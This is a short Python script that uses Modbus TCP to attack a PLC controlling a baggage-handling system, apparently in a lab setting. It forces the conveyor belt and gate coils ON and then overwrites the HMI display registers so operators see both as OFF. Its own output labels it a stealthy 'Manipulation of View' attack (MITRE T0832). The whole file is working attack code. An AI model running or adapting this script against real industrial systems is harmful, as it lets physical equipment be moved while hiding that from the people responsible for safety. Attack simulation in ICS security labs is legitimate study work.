from pymodbus.client import ModbusTcpClient
PLC="172.20.20.10"
c=ModbusTcpClient(PLC,port=502); c.connect()
print("[STEALTH] Manipulation of View attack (MITRE T0832)")
c.write_coil(0,True); c.write_coil(1,True)
print("[STEALTH] Actuators forced ON (REAL state): Belt=ON  Gate=ON")
c.write_register(0,0); c.write_register(1,0)
print("[STEALTH] HMI display registers spoofed -> show Belt=OFF Gate=OFF (FAKE)")
print("[STEALTH] Operator sees NORMAL while the baggage system is compromised.")
c.close()
